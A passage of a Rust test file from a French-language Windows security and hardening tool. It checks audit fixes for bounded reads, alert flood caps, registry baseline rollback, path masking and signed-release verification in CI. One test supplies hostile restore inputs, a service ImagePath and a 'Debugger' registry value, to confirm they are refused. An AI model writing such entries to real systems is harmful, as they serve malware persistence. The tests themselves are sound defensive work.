        assert_eq!(liste[0].etat, "en_cours", "entrée laissée telle quelle");
        assert!(messages.iter().any(|m| m.contains("nom de copie refusé")), "{messages:?}");
    }
    let _ = std::fs::remove_dir_all(&d);
}

/// B2 et B8 : adresse du manifeste revalidée à chaque vérification et passée par --url ; commandes qui réécrivent
/// config.json refusées en échec de la protection du dossier (contrôle de câblage)
#[test]
fn audit_b2_b8_cablage() {
    let maj = include_str!("maj.rs").replace("\r\n", "\n");
    let t = &maj[maj.find("fn telecharger(").unwrap()..];
    let t = &t[..t.find("\n}").unwrap()];
    assert!(t.contains(".arg(\"--url\")\n        .arg(url)"), "adresse par --url (B2)");
    let v = &maj[maj.find("fn verifier(config: &ConfigMaj").unwrap()..];
    let avant = &v[..v.find("telecharger(&config.url").unwrap()];
    assert!(avant.contains("commun::adresse_manifeste_simple(&config.url)"), "adresse revalidée avant le téléchargement (B2)");
    // B8, relecture de #173 (D1 à D3) : un seul point d'écriture de config.json, gardé en échec de protection ; plus
    // aucune écriture directe ailleurs dans le service
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    let g = &m[m.find("fn ecrire_config(config: &commun::Config)").expect("ecrire_config")..];
    let g = &g[..g.find("\n}").unwrap()];
    let garde = g.find("commun::echec_protection().is_some()").expect("garde");
    assert!(garde < g.find(r#"commun::ecrire("config.json", config)"#).expect("écriture"), "garde avant l'écriture");
    assert_eq!(m.matches(r#"ecrire("config.json""#).count(), 1, "une seule écriture de config.json dans moniteur.rs");
    // Tout service-rs/src, hors fichiers de tests et hors moniteur.rs (relecture de #173, R2)
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
    let mut vus = 0;
    for f in std::fs::read_dir(&src).unwrap().flatten() {
        let nom = f.file_name().to_string_lossy().to_string();
        if !nom.ends_with(".rs") || nom.starts_with("tests") || nom == "moniteur.rs" {
            continue;
        }
        vus += 1;
        let texte = std::fs::read_to_string(f.path()).unwrap();
        assert!(!texte.contains(r#"ecrire("config.json""#) && !texte.contains(r#"ecrire_dans("config.json""#), "écriture directe de config.json dans {nom}");
    }
    assert!(vus > 30, "modules lus : {vus}");
    for bras in [r#""config" => {"#, r#""reglages" => {"#, r#""majConfig" => {"#, r#""notifications" | "testerNotifications" => {"#] {
        let b = &m[m.find(bras).unwrap()..];
        let avant = &b[..b.find("ecrire_config(&self.config)").unwrap()];
        assert!(avant.contains("commun::echec_protection().is_some()"), "{bras} refusé en amont, message clair (B8)");
    }
    // R3 : le refus des notifications vaut pour les deux actions (enregistrer_secrets écrit notifications.json)
    let n = &m[m.find(r#""notifications" | "testerNotifications" => {"#).unwrap()..];
    let n = &n[..n.find("crate::notifications::enregistrer_secrets").unwrap()];
    assert!(n.contains("\n                if commun::echec_protection().is_some() {") && !n.contains("action == \"notifications\" &&"),
            "notifications et testerNotifications refusées avant enregistrer_secrets (S173-02, R3)");
    for f in [include_str!("moniteur.rs"), include_str!("siem.rs")] {
        assert!(!f.contains("Instant::now() - Duration"), "aucune soustraction d'Instant qui panique (A1)");
    }
}

// ------------------------------------------------------------ audit du 2026-11-14, lot 2 (lectures bornées)

/// A3 : un fichier des profils lu en SYSTEM est borné ; au-delà de la borne, rien n'est rendu (pas de JSON tronqué)
#[test]
fn audit_a3_lecture_profil_bornee() {
    use crate::hygiene::lire_profil_borne;
    let d = std::env::temp_dir().join(format!("der4tizer-audit-a3-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    struct Menage(std::path::PathBuf);
    impl Drop for Menage { fn drop(&mut self) { let _ = std::fs::remove_dir_all(&self.0); } }
    let _menage = Menage(d.clone());
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("manifest.json");
    std::fs::write(&f, vec![b'a'; 100]).unwrap();
    assert_eq!(lire_profil_borne(&f, 100).map(|t| t.len()), Some(100), "à la borne : lu");
    assert_eq!(lire_profil_borne(&f, 99), None, "au-delà de la borne : rien");
    assert_eq!(lire_profil_borne(&d.join("absent.json"), 100), None);
    let _ = std::fs::remove_dir_all(&d);
}

/// A2 et A8 : lectures à échéance pendant le cycle et la pose des leurres (contrôle de câblage)
#[test]
fn audit_a2_a8_cablage() {
    let r = include_str!("reponse.rs");
    let o = &r[r.find("pub fn origine(chemin: &str)").unwrap()..];
    let o = &o[..o.find("\n}").unwrap()];
    assert!(o.contains(r#"natif::lecture_fichier("marque""#) && o.contains("lire_marque_internet(&c)") && !o.contains("read_to_string"),
            "marque Internet bornée à 4 Ko et à échéance (A2)");
    let h = include_str!("hygiene.rs");
    let p = &h[h.find("let noms = noms_leurres();").unwrap()..];
    let p = &p[..p.find("FICHIER_LEURRES, &liste").unwrap()];
    assert!(!p.contains("empreinte_verifiee(&f)") && p.contains("empreinte_a_echeance(&f)"), "empreinte des leurres à échéance (A8)");
    let i = &h[h.find("pub fn inventaire_extensions()").unwrap()..];
    let i = &i[..i.find("\n}").unwrap()];
    assert!(!i.contains("fs::read_to_string"), "fichiers d'extensions lus bornés, sans suivre de lien (A3)");
}

/// S175-03 : au-delà de 20 nouvelles extensions au même relevé, une seule alerte de synthèse (les 1 000 alertes
/// gardées ne sont pas chassées)
#[test]
fn audit_s175_03_alertes_extensions_plafonnees() {
    use crate::hygiene::{nouvelles_extensions, Extension};
    let mut connues = std::collections::HashMap::new();
    let mut liste: Vec<Extension> = (0..500).map(|i| Extension { navigateur: "Chrome (Default)".into(), id: format!("id{i}"), nom: format!("ext{i}"), ..Default::default() }).collect();
    let a = nouvelles_extensions(&mut liste, &mut connues, false);
    assert_eq!(a.len(), 21, "20 alertes puis une synthèse");
    assert!(a[20].raisons.contains("480 autre(s)"), "{}", a[20].raisons);
    assert_eq!(connues.len(), 500, "toutes mémorisées : pas d'alerte au relevé suivant");
    assert!(nouvelles_extensions(&mut liste, &mut connues, false).is_empty());
}

/// S175-01 et S175-02 : leurre hors délai gardé dans la liste, audit posé avant le second contrôle ; origine hors
/// délai jamais mise en cache (contrôle de câblage)
#[test]
fn audit_s175_01_02_cablage() {
    let h = include_str!("hygiene.rs").replace("\r\n", "\n");
    let p = &h[h.find("let noms = noms_leurres();").unwrap()..];
    let p = &p[..p.find("FICHIER_LEURRES, &liste").unwrap()];
    assert!(p.contains("commun::lire(FICHIER_LEURRES)") && p.matches("garder_precedent(&mut liste, &f)").count() == 2, "leurre hors délai gardé (S175-01 ; empreinte avant, pose sur un seul handle S268-04)");
    // S175-01 : l'audit est posé dans la même ouverture que la lecture de l'empreinte (S268-04), jamais après elle
    let q = &h[h.find("fn poser_a_echeance(").unwrap()..];
    let q = &q[..q.find("
}
").unwrap()];
    assert!(q.contains("poser_audit_par_handle(") && q.contains("empreinte_lue") && p.contains("let e = match poser_a_echeance(&f)"), "audit avant la lecture de l'empreinte (S175-01)");
    let m = include_str!("moniteur.rs");
    assert!(!m.contains("self.origines.entry(chemin.clone()).or_insert_with"), "origine hors délai jamais en cache (S175-02)");
    assert!(m.contains("if reponse::origine_a_garder(&o) {"), "origine hors délai jamais en cache (S175-02)");
}

/// S175-02 : décision pure de mise en cache de l'origine
#[test]
fn audit_s175_02_origine_hors_delai_pas_en_cache() {
    use crate::reponse::{origine_a_garder, Origine};
    assert!(origine_a_garder(&None), "pas de chemin : rien à relire");
    assert!(origine_a_garder(&Some(Origine { zone: 3, ..Default::default() })), "marque lue : gardée");
    assert!(origine_a_garder(&Some(Origine::default())), "sans marque, lue à temps : gardée");
    assert!(!origine_a_garder(&Some(Origine { hors_delai: true, ..Default::default() })), "hors délai : relue au passage suivant");
}

/// S175-04 : plafond par profil appliqué pendant l'énumération, avant la lecture du manifeste ; troncature signalée
#[test]
fn audit_s175_04_plafond_par_profil() {
    let a = crate::hygiene::alerte_inventaire_tronque(7);
    assert_eq!(a.regle, "EXT-001");
    assert_eq!(a.niveau, "Alerte");
    assert!(a.raisons.contains("PARTIEL") && a.raisons.contains("7 extension(s)"), "{}", a.raisons);
    let h = include_str!("hygiene.rs");
    let i = &h[h.find("pub(crate) fn inventaire_extensions_borne()").unwrap()..];
    let i = &i[..i.find("\n}").unwrap()];
    assert!(i.contains("let debut_profil = l.len();"), "compte par profil");
    let chrome = &i[i.find("for ext in exts").unwrap()..];
    assert!(chrome.find("MAX_EXTENSIONS_PAR_PROFIL").unwrap() < chrome.find("lire_profil_borne").unwrap(), "plafond avant la lecture du manifeste");
    assert!(chrome.find("examines += 1;").unwrap() < chrome.find("read_dir(ext.path())").unwrap() && chrome.contains("examines > MAX_DOSSIERS_PAR_PROFIL"), "dossiers examinés comptés avant toute lecture (S175-07)");
    let v = &h[h.find("pub fn verifier_extensions()").unwrap()..];
    assert!(v.contains("if tronquees > 0 {") && v.contains("alerte_inventaire_tronque(tronquees)"), "troncature signalée");
}

// ------------------------------------------------------------ audit du 2026-11-14, lot 3 (tables bornées)

/// A6, A7, S176-01 : budget par catégorie, une synthèse par catégorie ; une inondation d'une catégorie ne tait pas les
/// autres (usurpation de passerelle après une inondation d'options DHCP)
#[test]
fn audit_a6_a7_admission_plafonnee() {
    use crate::commun::{admettre_cle, Admission};
    use std::time::Duration;
    let mut deja = std::collections::HashMap::new();
    let h = Duration::from_secs(3600);
    for i in 0..3 {
        assert_eq!(admettre_cle(&mut deja, format!("dhcp|10.0.0.{i}"), h, 3), Admission::Nouvelle);
    }
    assert_eq!(admettre_cle(&mut deja, "dhcp|10.0.0.1".into(), h, 3), Admission::Deja, "clé déjà vue");
    assert_eq!(admettre_cle(&mut deja, "dhcp|10.0.0.9".into(), h, 3), Admission::PlafondAtteint("dhcp".into()), "synthèse de la catégorie");
    for i in 10..1000 {
        assert_eq!(admettre_cle(&mut deja, format!("dhcp|10.0.{i}.1"), h, 3), Admission::PlafondDejaSignale, "plus rien dans cette catégorie");
    }
    assert_eq!(admettre_cle(&mut deja, "arp-double|10.0.0.254".into(), h, 3), Admission::Nouvelle, "les autres catégories restent signalées (S176-01)");
    assert_eq!(admettre_cle(&mut deja, "ja3|abc".into(), h, 3), Admission::Nouvelle);
    assert!(deja.len() <= 6, "table bornée : {}", deja.len());
    // S176-04 : une catégorie maintenue sous son budget ne fait pas grossir la table sans fin (clés expirées purgées)
    let mut deja = std::collections::HashMap::new();
    for i in 0..10_000 {
        admettre_cle(&mut deja, format!("port|{i}"), Duration::ZERO, 100);
    }
    assert!(deja.len() <= 100 * 16 + 1, "table purgée : {}", deja.len());
    let mut deja = std::collections::HashMap::new();
    for i in 0..3 {
        admettre_cle(&mut deja, format!("port|k{i}"), Duration::ZERO, 3);
    }
    assert_eq!(admettre_cle(&mut deja, "port|neuve".into(), Duration::ZERO, 3), Admission::Nouvelle, "clés expirées : place libre");
}

/// A5 : files de corrélation bornées par clé et en nombre de clés ; la clé la moins récente est oubliée
#[test]
fn audit_a5_files_de_correlation_bornees() {
    use crate::siem::{borner_cles, MAX_CLES};
    use std::collections::{HashMap, VecDeque};
    use std::time::Instant;
    let mut t: HashMap<String, VecDeque<(Instant, String)>> = HashMap::new();
    for i in 0..MAX_CLES {
        t.insert(format!("10.0.{}.{}", i / 250, i % 250), VecDeque::from([(Instant::now(), String::new())]));
    }
    let la_plus_vieille = "10.0.0.0".to_string();
    t.get_mut(&la_plus_vieille).unwrap()[0].0 = Instant::now().checked_sub(std::time::Duration::from_secs(60)).unwrap();
    borner_cles(&mut t, "203.0.113.5", |f| f.back().map(|x| x.0));
    assert!(t.len() < MAX_CLES && !t.contains_key(&la_plus_vieille), "place faite pour une source nouvelle");
    // S176-02 : une inondation de comptes locaux n'évince pas la file d'une adresse distante (plusieurs échecs)
    let mut t: HashMap<String, VecDeque<(Instant, String)>> = HashMap::new();
    let ancien = Instant::now().checked_sub(std::time::Duration::from_secs(120)).unwrap();
    t.insert("203.0.113.7".into(), VecDeque::from(vec![(ancien, String::new()); 4]));
    for i in 0..MAX_CLES - 1 {
        t.insert(format!("compte essai{i}"), VecDeque::from([(Instant::now(), String::new())]));
    }
    for i in 0..3 * MAX_CLES {
        let cle = format!("compte inondation{i}");
        borner_cles(&mut t, &cle, |f| f.back().map(|x| x.0));
        t.entry(cle).or_default().push_back((Instant::now(), String::new()));
    }
    assert_eq!(t.get("203.0.113.7").map(|f| f.len()), Some(4), "file de l'adresse distante gardée (S176-02)");
    assert!(t.len() <= MAX_CLES);
    let s = include_str!("siem.rs");
    assert!(s.matches("while file.len() > MAX_PAR_CLE").count() == 2, "files bornées par clé (échecs, alertes par programme)");
}

#[test]
fn baseline_u_textes_et_bureau_distance() {
    // Relecture de la baseline du 2026-11-20, bloc U et T2 : les effets sur l'usage du poste sont dits, et la règle qui
    // coupe le Bureau à distance n'est pas emportée par le profil entier quand il est en service
    use crate::baseline::{retirer_bureau_distance, REGLES};
    // U1 : décision pure
    assert!(retirer_bureau_distance(5, Some(true)), "profil entier, RDP actif : laissée de côté");
    assert!(retirer_bureau_distance(5, None), "profil entier, état illisible : laissée de côté");
    assert!(!retirer_bureau_distance(5, Some(false)), "profil entier, RDP coupé : appliquée");
    assert!(!retirer_bureau_distance(1, Some(true)), "seule : choix explicite, appliquée");
    // T2 : chaque règle qui change l'usage du poste le dit
    for id in ["reseau.bureau-distance", "systeme.uac", "reseau.invite-smb", "systeme.lsa"] {
        let r = REGLES.iter().find(|r| r.id == id).unwrap_or_else(|| panic!("{id} absente"));
        assert!(!r.compat.trim().is_empty(), "{id} : compatibilité vide");
    }
    // U3 : les réglages Defender posés par stratégie disent l'effet sur Sécurité Windows
    for r in REGLES.iter().filter(|r| r.id.starts_with("defender.") && r.mecanismes.iter().any(|m| matches!(m, crate::baseline::Mecanisme::Registre { .. }))) {
        assert!(r.compat.contains("géré par votre organisation"), "{} : effet sur Sécurité Windows non dit", r.id);
    }
    // U4, U5 : la confirmation du profil et l'en-tête ne promettent plus « sans effet de bord »
    let src = include_str!("baseline.rs");
    assert!(!src.contains("sans effet de bord notable"));
    assert!(src.contains("if regles.iter().any(|r| r.id == \"reseau.bureau-distance\") && retirer_bureau_distance(demandees, bureau_distance_actif())"));
    let gui = include_str!("../../src/Gui.cs");
    let q = gui.lines().find(|l| l.contains("QuestionRecommande =")).expect("question du profil");
    assert!(q.contains("Bureau à distance") && q.contains("élévation") && q.contains("invité"), "effets dits dans la confirmation");
    let langue = include_str!("../../src/Langue.cs");
    assert!(langue.contains("Remote Desktop is turned off"), "traduction de la confirmation");
}

#[test]
fn baseline_s218_valeur_plus_stricte_et_journal_jamais_reduit() {
    // Audit de #218 : RunAsPPL = 1 déjà en place n'est pas remplacé par 2 (S218-01) ; un journal plus grand que la
    // cible n'est jamais réduit (S218-02) ; le canal remis à l'annulation est celui de la règle (S218-03)
    use crate::baseline::{deja_plus_stricte, taille_a_poser, Valeur::Dword};
    assert!(deja_plus_stricte("RunAsPPL", &Dword(2), Some("1")), "verrou UEFI déjà choisi : gardé");
    assert!(!deja_plus_stricte("RunAsPPL", &Dword(2), Some("2")));
    assert!(!deja_plus_stricte("RunAsPPL", &Dword(2), Some("0")));
    assert!(!deja_plus_stricte("RunAsPPL", &Dword(2), None));
    assert!(!deja_plus_stricte("RunAsPPL", &Dword(2), Some("abc")));
    assert!(taille_a_poser(20 * 1024 * 1024, 1_048_576), "20 Mo < 1 Go : à poser");
    assert!(!taille_a_poser(1_073_741_824, 1_048_576), "déjà 1 Go : rien");
    assert!(!taille_a_poser(4 * 1_073_741_824, 1_048_576), "4 Go : jamais réduit");
    let src = include_str!("baseline.rs");
    assert!(src.contains("if a_poser && ecriture_retenue(cle, nom, valeur, &autres) && !deja_plus_stricte(nom, valeur, lire_registre(cle, nom).as_deref()) {"));
    assert!(src.contains("if lire_taille_journal(canal).map(|t| taille_a_poser(t, *ko)).unwrap_or(false) {"), "forcer_tailles ne réduit jamais");
    assert!(src.contains("if !deja_assez_grands.contains(&canal) {"));
    assert!(src.contains(".filter(|_| canal_de_la_regle)"), "canal recoupé avec la règle");
}

#[test]
fn baseline_s219_strategie_de_taille_abaissee_jamais_masquee() {
    // Audit de #219, S219-01 : une stratégie de taille présente mais plus petite que la cible n'est jamais masquée par
    // la taille effective, et elle est réécrite à l'application
    use crate::baseline::strategie_taille_a_ecrire;
    let un_go = 1_073_741_824u64;
    assert!(strategie_taille_a_ecrire(un_go, 1_048_576, Some("20480")), "stratégie abaissée à 20 Mo, journal encore à 1 Go : réécrite");
    assert!(!strategie_taille_a_ecrire(un_go, 1_048_576, None), "pas de stratégie, journal assez grand : rien");
    assert!(strategie_taille_a_ecrire(20 * 1024 * 1024, 1_048_576, None), "pas de stratégie, journal trop petit : écrite");
    assert!(!strategie_taille_a_ecrire(un_go, 1_048_576, Some("1048576")), "stratégie à la cible : rien de plus");
    assert!(strategie_taille_a_ecrire(un_go, 1_048_576, Some("abc")), "stratégie illisible : réécrite");
    let src = include_str!("baseline.rs");
    assert!(src.contains("a_poser = strategie_taille_a_ecrire(taille, *ko, lire_registre(cle, nom).as_deref());"));
    assert!(src.contains("                if actuel.is_none() {"), "taille effective prise seulement sans stratégie");
    // S219-03 : la stratégie du Bureau à distance est lue avant la clé système
    assert!(src.contains(r#"lire(r"SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services").or_else(|| lire(r"SYSTEM\CurrentControlSet\Control\Terminal Server"))?"#));
    // S219-02 : destination stable
    assert!(src.contains("a.destination = \"baseline : réglages Defender\".into();"));
}

#[test]
fn baseline_d1_d2_prerelecture_219() {
    // D1 : la conformité par la taille effective, extraite en décision pure
    use crate::baseline::conforme_par_taille_effective;
    let un_go = 1_073_741_824u64;
    assert!(conforme_par_taille_effective(None, Some(un_go), 1_048_576), "sans stratégie, 1 Go pour 1 Go : conforme");
    assert!(conforme_par_taille_effective(None, Some(4 * un_go), 1_048_576), "plus grand : conforme");
    assert!(!conforme_par_taille_effective(None, Some(20 * 1024 * 1024), 1_048_576), "plus petit : jamais conforme");
    assert!(!conforme_par_taille_effective(None, None, 1_048_576), "taille illisible : jamais conforme");
    assert!(!conforme_par_taille_effective(Some("20480"), Some(un_go), 1_048_576), "stratégie présente : jamais par ce chemin");
    let src = include_str!("baseline.rs");
    assert!(src.contains("if conforme_par_taille_effective(actuel.as_deref(), t, *ko) {"));
    // D2 : les écartements comptent les règles demandées ; tout écarté = rien d'écrit
    assert!(src.contains("retirer_lsa(demandees, lsa_applicable(build_windows()))?"));
    assert!(src.contains("retirer_bureau_distance(demandees, bureau_distance_actif())"));
    assert!(!src.contains("retirer_bureau_distance(regles.len(), bureau_distance_actif())"));
    assert!(src.contains("return Ok(format!(\"Aucune règle appliquée.{note}\"));"));
}

#[test]
fn baseline_t3_annulation_rend_les_valeurs_d_origine_apres_gpupdate() {
    // Passage T3 en VM du 2026-11-20 : l'annulation de systeme.uac effaçait les valeurs d'origine, remises avant la
    // mise à jour des stratégies qui les retire ; elles sont remises et relues après (limite S215-05 levée)
    use crate::baseline::{strategie_taille_a_ecrire, valeur_remise, valeur_satisfaite, Valeur::Dword};
    assert!(valeur_remise("5", Some("5")) && valeur_remise("1", Some(" 1 ")));
    assert!(!valeur_remise("5", None), "effacée : non remise");
    assert!(!valeur_remise("5", Some("2")));
    let src = include_str!("baseline.rs");
    let d = src.find("pub fn annuler(").unwrap();
    let corps = &src[d..];
    let gp = corps.find("let echec_gpupdate = gpo::gpupdate().err();").expect("gpupdate");
    let rm = corps.find("let pas_remises = remettre_valeurs(&valeurs_a_remettre);").expect("remise après gpupdate");
    assert!(rm > gp, "valeurs d'origine remises après gpupdate");
    assert!(corps.contains("valeurs_a_remettre.retain(|(c, nm, _, _, _)| !ajouts.iter()"), "réglage partagé encore utilisé : non remis");
    // S219-05 : une stratégie de taille plus grande que la cible satisfait la règle et n'est jamais abaissée
    assert!(valeur_satisfaite("MaxSize", &Dword(1_048_576), Some("2097152")));
    assert!(!valeur_satisfaite("MaxSize", &Dword(1_048_576), Some("20480")));
    assert!(!strategie_taille_a_ecrire(20 * 1024 * 1024, 1_048_576, Some("2097152")), "2 Go posés : jamais réécrits à 1 Go");
    assert!(strategie_taille_a_ecrire(1_073_741_824, 1_048_576, Some("20480")), "abaissée : réécrite");
}

#[test]
fn baseline_s220_entree_etrangere_refusee_et_type_garde() {
    // Audit de #220 : une entrée de la sauvegarde étrangère à la règle n'est jamais écrite (S220-01) ; une valeur
    // texte du catalogue (règle ASR) est remise en texte (S220-02)
    use crate::baseline::{mecanisme_de, Valeur::Texte, REGLES};
    let uac = REGLES.iter().find(|r| r.id == "systeme.uac").unwrap();
    assert!(mecanisme_de(uac, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "enablelua").is_some(), "casse ignorée");
    assert!(mecanisme_de(uac, r"SYSTEM\CurrentControlSet\Services\X", "ImagePath").is_none(), "clé étrangère refusée");
    assert!(mecanisme_de(uac, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "Debugger").is_none(), "nom étranger refusé");
    let asr = REGLES.iter().find(|r| r.id == "asr.courriel").unwrap();
    let texte = asr.mecanismes.iter().find_map(|m| match m { crate::baseline::Mecanisme::Registre { cle, nom, valeur: Texte(_) } => Some((*cle, *nom)), _ => None }).expect("mécanisme texte");
    assert!(matches!(mecanisme_de(asr, texte.0, texte.1), Some(Texte(_))), "type texte connu");
    let src = include_str!("baseline.rs");
    assert!(src.contains("let Some(catalogue) = mecanisme_de(r, cle, nom) else {"));
    assert!(src.contains("(false, Ok(d)) => k.set_value(nom, &d).is_ok(),"), "texte jamais converti en nombre");
}

#[test]
fn baseline_d1_d2_prerelecture_220() {
    // D2 : la remise exige l'écriture ET la bonne valeur relue
    use crate::baseline::remise_reussie;
    assert!(remise_reussie(true, "1", Some("1")));
    assert!(!remise_reussie(false, "1", Some("1")), "écriture en échec : jamais réussie");
    assert!(!remise_reussie(true, "1", Some("0")), "mauvaise valeur relue");
    assert!(!remise_reussie(true, "1", None), "valeur absente");
    let src = include_str!("baseline.rs");
    assert!(src.contains("!remise_reussie(ecrit, v, lire_registre(cle, nom).as_deref())"));
    // D1 : une remise en échec remet la règle dans la sauvegarde et dit la valeur d'origine
    assert!(src.contains("sauvegarde.regles.insert(id.to_string(), o.clone());"));
    assert!(src.contains("let gardee = match ecrire_sauvegarde(&sauvegarde) {"));
    assert!(src.contains(r#"format!("{}\\{} = {}", x.0, x.1, commun::masquer_chemin(&x.2))"#), "valeur d'origine dans le message, chemin masqué");
}

#[test]
fn baseline_s220_03_et_04_messages() {
    // Audit de #220 : l'entrée étrangère est citée (S220-03) ; la valeur d'origine dite a son chemin de profil masqué
    // (S220-04)
    use crate::baseline::message_non_remises;
    assert_eq!(message_non_remises(&[], &[]), "");
    let m = message_non_remises(&["systeme.uac"], &["systeme.uac : SYSTEM\\X\\ImagePath".to_string()]);
    assert!(m.contains("non remise pour : systeme.uac"), "{m}");
    assert!(m.contains("étrangère(s) à la règle") && m.contains("SYSTEM\\X\\ImagePath"), "{m}");
    let src = include_str!("baseline.rs");
    assert!(src.contains("etrangeres.push(commun::borner_texte(&format!("));
    assert!(src.contains("commun::masquer_chemin(&x.2)"));
    assert_eq!(crate::commun::masquer_chemin(r"C:\Users\quelquun\journaux\x.evtx"), r"%USERPROFILE%\journaux\x.evtx");
}

#[test]
fn masquage_s221_toutes_les_formes_de_profil_et_texte_borne() {
    // Audit de #221 : toutes les formes d'un dossier de profil sont masquées, où qu'elles soient (S221-01) ; un texte
    // venu de la sauvegarde est borné (S221-02)
    use crate::commun::{borner_texte, masquer_chemin};
    let p = "%USERPROFILE%";
    assert_eq!(masquer_chemin(r"C:\Users\marie\a.txt"), format!(r"{p}\a.txt"));
    assert_eq!(masquer_chemin("C:/Users/marie/a.txt"), format!("{p}/a.txt"));
    assert_eq!(masquer_chemin(r"\\?\C:\Users\marie\a.txt"), format!(r"{p}\a.txt"));
    assert_eq!(masquer_chemin(r"%SystemDrive%\Users\marie\a.txt"), format!(r"{p}\a.txt"));
    assert_eq!(masquer_chemin(r"journal = D:\users\Marie Curie"), format!("journal = {p}"), "nom de profil avec espace masqué en entier");
    assert_eq!(masquer_chemin(r"a C:\Users\x\b ; C:\Users\y\c"), format!(r"a {p}\b ; {p}\c"), "toutes les occurrences");
    assert_eq!(masquer_chemin(r"C:\Program Files\App\a.exe"), r"C:\Program Files\App\a.exe");
    assert_eq!(masquer_chemin(r"C:\Users"), r"C:\Users", "dossier racine seul : rien à masquer");
    let long = "x".repeat(10_000);
    let b = borner_texte(&long, 200);
    assert_eq!(b.chars().count(), 201, "200 caractères et l'ellipse");
    assert_eq!(borner_texte(r"C:\Users\marie\k", 200), format!(r"{p}\k"));
    let m = crate::baseline::message_non_remises(&[], &(0..8).map(|i| format!("r{i}")).collect::<Vec<_>>());
    assert!(m.contains("r4") && !m.contains("r5") && m.contains("et 3 autre(s)"), "{m}");
    crate::tests::torturer_texte(r"\\?\C:\Users\marie\x", &mut |t| { let _ = masquer_chemin(t); let _ = borner_texte(t, 10); });
}


#[test]
fn publication_echec_ferme_sans_signature_epinglee() {
    // Plan avant la première version signée, bloc 0.1 (2026-11-21) : un tag v* ne publie rien si le MSI et les deux
    // exécutables ne portent pas une signature valide, horodatée, d'une clé de CLE_SIGNATURE
    let wf = include_str!("../../.github/workflows/publication.yml");
    let verif = wf.find("./verifier-signatures.ps1 -Cles \"$env:CLES\" -Fichiers bin/deR4Tizer.msi, bin/deR4TizerSvc.exe, bin/deR4Tizer.exe").expect("vérification des signatures");
    let envoi = wf.find("name: version").expect("artefact transmis à « publier »");
    assert!(verif < envoi, "vérification avant la transmission des fichiers");
    assert!(!wf[verif - 300..verif].contains("if:"), "la vérification n'est jamais sautée");
    let publier = wf.find("  publier:").expect("job publier");
    assert!(wf[publier..].contains("needs: signer"), "publier dépend de signer");
    let s = include_str!("../../verifier-signatures.ps1");
    assert!(s.contains("if ($liste.Count -eq 0 -or $invalides.Count)"), "clés vides ou invalides : refus");
    assert!(s.contains("if ($s.Status -ne 'Valid')") && s.contains("TimeStamperCertificate") && s.contains("if ($cle -notin $liste)"));
    assert!(s.contains("PublicKey.EncodedKeyValue.RawData"), "même empreinte que natif::cle_signataire_verifiee");
}

#[test]
fn publication_aucun_nom_de_titulaire_dans_le_journal() {
    // Prérelecture de #226 : le journal de GitHub Actions est public ; le script n'écrit jamais le sujet ni
    // l'émetteur du certificat (le nom du titulaire), seulement l'empreinte de la clé
    let s = include_str!("../../verifier-signatures.ps1");
    for interdit in [".Subject", ".Issuer", "FriendlyName", "GetNameInfo"] {
        assert!(!s.contains(interdit), "{interdit} dans la sortie possible du script");
    }
}

#[test]
fn publication_tag_jamais_insere_et_revocation_verifiee() {
    // Audit de #226 : le nom du tag ne passe que par l'environnement et doit être vX.Y(.Z) (S226-01) ; publier exige
    // l'environnement « publication » (S226-02) ; la révocation est vérifiée en ligne, inconnu = refus (S226-03)
    let wf = include_str!("../../.github/workflows/publication.yml");
    let hors_env: Vec<&str> = wf.lines().filter(|l| l.contains("${{ github.ref_name }}") && !l.trim_start().starts_with("REF:")).collect();
    assert!(hors_env.is_empty(), "nom du tag inséré dans un script : {hors_env:?}");
    assert!(wf.matches(r"-cnotmatch '^v\d+\.\d+(\.\d+)?$'").count() >= 2, "forme du tag validée avant le manifeste");
    assert!(wf.contains(r#"[[ "$REF" =~ ^v[0-9]+\.[0-9]+(\.[0-9]+)?$ ]]"#), "forme du tag validée dans publier");
    let publier = wf.find("  publier:").unwrap();
    assert!(wf[publier..].contains("environment: publication"), "approbation exigée pour publier");
    let s = include_str!("../../verifier-signatures.ps1");
    assert!(s.contains("X509RevocationMode]::Online") && s.contains("X509RevocationFlag]::EntireChain"));
}

#[test]
fn publication_chaine_par_liste_d_acceptation_et_essai_reel() {
    // Revue externe du 2026-11-21, défaut 1 : seuls NoError et NotTimeValid (signature horodatée) passent ; tout autre
    // état de la chaîne refuse. Défaut 2 : le script est exécuté dans la CI (maj.ps1) sur de vrais paquets signés
    let s = include_str!("../../verifier-signatures.ps1");
    assert!(s.contains("$autres = @($etats | Where-Object { $_ -notin 'NoError', 'NotTimeValid' })"), "liste d'acceptation");
    assert!(s.contains("if ($autres.Count -or (-not $ok -and -not $seulExpire))"), "échec de construction sans seul « expiré » : refus");
    assert!(!s.contains("$bloquants"), "plus de liste de refus");
    assert!(s.contains("$seulExpire = $etats -contains 'NotTimeValid' -and $autres.Count -eq 0"), "Build faux : NotTimeValid exigé (S233-01)");
    let m = include_str!("../../tests/integration/maj.ps1");
    assert!(m.contains("@('pwsh.exe', 'powershell.exe')") && m.contains("codes différents selon l'hôte"), "les deux hôtes PowerShell (S233-02)");
    for cas in ["liste de clés vide, refus", "fichier non signé, refus", "clé non épinglée, horodatée, refus", "clé épinglée sans horodatage, refus",
        "certificat révoqué, horodaté, refus", "CRL injoignable, horodaté, refus", "clé épinglée, horodaté, chaîne et révocation vérifiées, accepté (code 0)"] {
        assert!(m.contains(&format!("'Publication : {cas}")), "cas d'essai réel absent : {cas}");
    }
    // Par -Command : une liste vide passée par -File arrive comme un argument manquant (prérelecture de #233, D1)
    assert!(m.contains("-Command \"& '$verifierSig' -Cles '$Cles' -Fichiers '$Fichier'; exit `$LASTEXITCODE\""), "le script lui-même est exécuté");
    assert!(m.contains("$horoAutre = Horodate \"$Nouvelle-autre\" 'autre'"), "clé non épinglée horodatée : la clé est bien comparée");
    assert!(m.contains("NonExecute \"Publication : script sous $h\""), "hôte absent dit (S233-03)");
}

#[test]
fn s110_14_droits_compte_et_hotes_de_scripts() {
    // Décision du mainteneur du 2026-11-21 (S110-14, S113-10, S114-01, S114-02)
    use crate::natif::{Ace, Securite};
    use crate::politique::{chemins_a_controler, genre_suspension_garanti as g, ouvert_en_ecriture as o, Genre::*};
    let ace = |sid: &str, masque: u32, autorise: bool| Ace { autorise, masque, sid: sid.into(), heritage_seul: false };
